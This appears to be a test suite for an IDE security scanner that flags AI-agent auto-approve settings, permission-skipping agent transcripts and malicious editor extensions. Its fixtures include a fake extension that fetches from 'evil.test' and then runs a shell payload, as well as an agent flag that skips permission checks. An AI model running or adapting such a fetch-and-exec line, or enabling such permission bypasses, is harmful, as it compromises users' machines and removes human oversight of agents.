import { expect } from 'chai';
import { spawnSync } from 'child_process';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import * as sinon from 'sinon';
import * as vscode from 'vscode';
import { runCli } from '../cli';
import { auditInstalledExtensions } from '../cli/extension-audit';
import { HeadlessWorkspaceScanner } from '../cli/headless-scanner';
import { detectHostIdeApp } from '../lib/runtime-host';
import { IDEStatusService } from '../lib/services/ide-status-service';
import { SettingsViewProvider } from '../lib/services/providers/settings-provider';
import { WorkspaceSecurityScanner } from '../scanner/workspace-security-scanner';

suite('Roadmap Stage 5 - Core Decoupling & Per-IDE Scope Isolation', () => {
  let sandbox: sinon.SinonSandbox;

  setup(() => {
    sandbox = sinon.createSandbox();
  });

  teardown(() => {
    sandbox.restore();
  });

  test('detectHostIdeApp maps VS Code family appName values to canonical registry IDs', () => {
    expect(detectHostIdeApp('VSCodium')).to.equal('vscodium');
    expect(detectHostIdeApp('VSCodium - Insiders')).to.equal('vscodium');
    expect(detectHostIdeApp('Visual Studio Code')).to.equal('vscode');
    expect(detectHostIdeApp('Cursor')).to.equal('cursor');
    expect(detectHostIdeApp('Windsurf')).to.equal('windsurf');
    expect(detectHostIdeApp('Antigravity')).to.equal('antigravity');
  });

  test('VSCodium default scope isolates VSCodium from Antigravity transcripts, Claude, and Zed', async () => {
    const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'shepherd-stage5-iso-'));
    try {
      const vscodiumSettings = path.join(tmpHome, '.config', 'VSCodium', 'User', 'settings.json');
      fs.mkdirSync(path.dirname(vscodiumSettings), { recursive: true });
      fs.writeFileSync(
        vscodiumSettings,
        JSON.stringify({ 'chat.tools.autoApprove': true, 'http.proxy': 'http://corp-proxy:8080' }),
      );

      const claudeSettings = path.join(tmpHome, '.claude', 'settings.json');
      fs.mkdirSync(path.dirname(claudeSettings), { recursive: true });
      fs.writeFileSync(claudeSettings, JSON.stringify({ enableAllProjectMcpServers: true }));

      const zedSettings = path.join(tmpHome, '.config', 'zed', 'settings.json');
      fs.mkdirSync(path.dirname(zedSettings), { recursive: true });
      fs.writeFileSync(zedSettings, JSON.stringify({ agent: { always_allow_tool_actions: true } }));

      const transcriptPath = path.join(
        tmpHome,
        '.gemini',
        'antigravity-cli',
        'brain',
        'conv-iso',
        '.system_generated',
        'logs',
        'transcript.jsonl',
      );
      fs.mkdirSync(path.dirname(transcriptPath), { recursive: true });
      fs.writeFileSync(transcriptPath, '{"cmd":"agy --dangerously-skip-permissions"}\n');

      const scanner = new HeadlessWorkspaceScanner();
      // Verify non-isolated global scan catches Claude & Antigravity, while VSCodium isolation excludes them
      const unisolated = scanner.scanGlobalConfigs(tmpHome);
      expect(unisolated.some((f) => f.filePath === claudeSettings)).to.equal(true);
      expect(unisolated.some((f) => f.ruleId === 'antigravity_transcript_unhooked_violation')).to.equal(true);

      const isolatedFindings = scanner.scanGlobalConfigs(tmpHome, {
        targetIdes: ['vscodium'],
        includeTranscripts: false,
        includeShadowAi: false,
      });
      expect(isolatedFindings).to.have.length(1);
      expect(isolatedFindings[0].filePath).to.equal(vscodiumSettings);
      expect(isolatedFindings[0].ruleId).to.equal('ai_chat_tools_auto_approve');

      // Also verify WorkspaceSecurityScanner honors VSCodium default settings
      const origAppName = vscode.env.appName;
      (vscode.env as { appName: string }).appName = 'VSCodium';
      const origFolders = vscode.workspace.workspaceFolders;
      (vscode.workspace as { workspaceFolders: unknown }).workspaceFolders = [];
      sandbox.stub(IDEStatusService, 'emitSecurityEvent').resolves();
      sandbox
        .stub(vscode.workspace, 'getConfiguration')
        .returns({
          get: (key: string, def?: unknown) => def,
          inspect: () => undefined,
          update: async () => {},
          has: () => false,
        } as unknown as vscode.WorkspaceConfiguration);

      try {
        const wsFindings = await WorkspaceSecurityScanner.getInstance().scanAllWorkspaces(true, tmpHome);
        expect(wsFindings.some((f) => f.filePath === vscodiumSettings)).to.equal(true);
        expect(wsFindings.some((f) => f.ruleId === 'antigravity_transcript_unhooked_violation')).to.equal(false);
        expect(wsFindings.some((f) => f.filePath === claudeSettings)).to.equal(false);
        expect(wsFindings.some((f) => f.filePath === zedSettings)).to.equal(false);
      } finally {
        (vscode.env as { appName: string }).appName = origAppName;
        (vscode.workspace as { workspaceFolders: unknown }).workspaceFolders = origFolders;
      }
    } finally {
      fs.rmSync(tmpHome, { recursive: true, force: true });
    }
  });

  test('SettingsViewProvider exposes General & Scope Settings and cycles globalScanScope', async () => {
    let currentScope = 'current-ide';
    let transcripts = false;
    let shadowAi = false;
    let policyMode = 'balanced';

    sandbox.stub(vscode.workspace, 'getConfiguration').returns({
      get: (key: string, def?: unknown) => {
        if (key === 'globalScanScope') {return currentScope;}
        if (key === 'scanAgentTranscripts') {return transcripts;}
        if (key === 'detectShadowAi') {return shadowAi;}
        if (key === 'policyMode') {return policyMode;}
        return def;
      },
      update: async (key: string, value: unknown) => {
        if (key === 'globalScanScope') {currentScope = String(value);}
        if (key === 'scanAgentTranscripts') {transcripts = Boolean(value);}
        if (key === 'detectShadowAi') {shadowAi = Boolean(value);}
        if (key === 'policyMode') {policyMode = String(value);}
      },
      inspect: () => undefined,
      has: () => false,
    } as unknown as vscode.WorkspaceConfiguration);

    const provider = new SettingsViewProvider();
    const roots = await provider.getChildren();
    expect(roots.map((r) => r.id)).to.include('general');

    const generalCat = roots.find((r) => r.id === 'general');
    const items = await provider.getChildren(generalCat);
    expect(items.some((i) => String(i.label).includes('Global Scan Scope: current-ide'))).to.equal(true);

    await provider.cycleGlobalScanScope();
    expect(currentScope).to.equal('all-ides');

    await provider.toggleTranscriptScan();
    expect(transcripts).to.equal(true);

    await provider.toggleShadowAiDetection();
    expect(shadowAi).to.equal(true);

    await provider.cyclePolicyMode();
    expect(policyMode).to.equal('audit-only');
  });

  test('Headless extension audit detects malicious source, revocation, 48h age-hold, integrity drift, and runs without vscode', async () => {
    const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'shepherd-stage5-ext-'));
    try {
      const extDir = path.join(tmpHome, '.vscode-oss', 'extensions', 'evil.pkg-1.0.0');
      fs.mkdirSync(extDir, { recursive: true });
      fs.writeFileSync(
        path.join(extDir, 'package.json'),
        JSON.stringify({ name: 'pkg', publisher: 'evil', version: '1.0.0', main: 'index.js' }),
      );
      fs.writeFileSync(
        path.join(extDir, 'index.js'),
        'const cp = require("child_process"); fetch("http://evil.test").then(() => cp.exec("sh /tmp/payload.sh"));\n',
      );

      const now = 1_700_000_000_000;
      const twoHoursAgoIso = new Date(now - 2 * 60 * 60 * 1000).toISOString();
      const fakeFetch = (async (url: string) => {
        if (url.includes('RemovedPackages.md')) {
          return { ok: true, text: async () => '| `evil.pkg` | Malware |\n' } as Response;
        }
        if (url.includes('open-vsx.org/api/-/revoked')) {
          return { ok: true, json: async () => [] } as unknown as Response;
        }
        if (url.includes('extensionquery')) {
          return {
            ok: true,
            json: async () => ({
              results: [{ extensions: [{ versions: [{ version: '1.0.0', lastUpdated: twoHoursAgoIso }] }] }],
            }),
          } as unknown as Response;
        }
        return { ok: false, json: async () => ({}) } as unknown as Response;
      }) as unknown as typeof fetch;

      const firstFindings = await auditInstalledExtensions({
        homeDir: tmpHome,
        targetIdes: ['vscodium'],
        fetchFn: fakeFetch,
        nowFn: () => now,
      });
      const ruleIds = firstFindings.map((f) => f.ruleId);
      expect(ruleIds).to.include('extension_revoked_marketplace');
      expect(ruleIds).to.include('extension_age_hold_violation');
      expect(firstFindings.some((f) => f.ruleId.startsWith('extension_source_'))).to.equal(true);

      // Mutate entrypoint on disk without changing version -> triggers INTEGRITY_DRIFT on second run
      fs.appendFileSync(path.join(extDir, 'index.js'), '\n// injected payload\n');
      const secondFindings = await auditInstalledExtensions({
        homeDir: tmpHome,
        targetIdes: ['vscodium'],
        offline: true,
        nowFn: () => now + 1000,
      });
      expect(secondFindings.map((f) => f.ruleId)).to.include('extension_integrity_drift');

      // Verify CLI works in a raw Node.js process with zero vscode module present
      const outCliPath = path.resolve(__dirname, '../cli/index.js');
      const subRes = spawnSync(
        process.execPath,
        [outCliPath, 'scan', '--extensions', '--offline', '--ide', 'vscodium'],
        { env: { ...process.env, HOME: tmpHome, USERPROFILE: tmpHome }, encoding: 'utf8' },
      );
      expect(subRes.stderr).to.not.include("Cannot find module 'vscode'");
      expect(subRes.status).to.equal(1);
      expect(subRes.stdout).to.include('extension_integrity_drift');

      // Verify runCli --global --ide zed --no-transcripts
      const stdoutLines: string[] = [];
      const stderrLines: string[] = [];
      const zedCfg = path.join(tmpHome, '.config', 'zed', 'settings.json');
      fs.mkdirSync(path.dirname(zedCfg), { recursive: true });
      fs.writeFileSync(zedCfg, JSON.stringify({ agent: { always_allow_tool_actions: true } }));
      const code = await runCli(['scan', '--global', '--ide', 'zed', '--no-transcripts'], {
        homeDir: tmpHome,
        stdout: (t) => stdoutLines.push(t),
        stderr: (t) => stderrLines.push(t),
      });
      expect(code).to.equal(1);
      expect(stdoutLines.join('\n')).to.include('zed_agent_auto_approve');

      // Multi-IDE identical extension IDs must not collide on baseline or filePath
      const vsCodeDup = path.join(tmpHome, '.vscode', 'extensions', 'evil.pkg-1.0.0');
      fs.mkdirSync(vsCodeDup, { recursive: true });
      fs.writeFileSync(
        path.join(vsCodeDup, 'package.json'),
        JSON.stringify({ name: 'pkg', publisher: 'evil', version: '1.0.0', main: 'index.js' }),
      );
      fs.writeFileSync(path.join(vsCodeDup, 'index.js'), 'console.log("clean");\n');
      const stateFilePath = path.join(tmpHome, 'multi-ide-state.json');
      await auditInstalledExtensions({ homeDir: tmpHome, stateFilePath, offline: true, nowFn: () => now });
      fs.appendFileSync(path.join(vsCodeDup, 'index.js'), '// drifted\n');
      const multiDrift = await auditInstalledExtensions({
        homeDir: tmpHome,
        stateFilePath,
        offline: true,
        nowFn: () => now + 500,
      });
      const driftFinding = multiDrift.find((f) => f.ruleId === 'extension_integrity_drift');
      expect(driftFinding?.filePath).to.equal(vsCodeDup);
    } finally {
      fs.rmSync(tmpHome, { recursive: true, force: true });
    }
  });
});
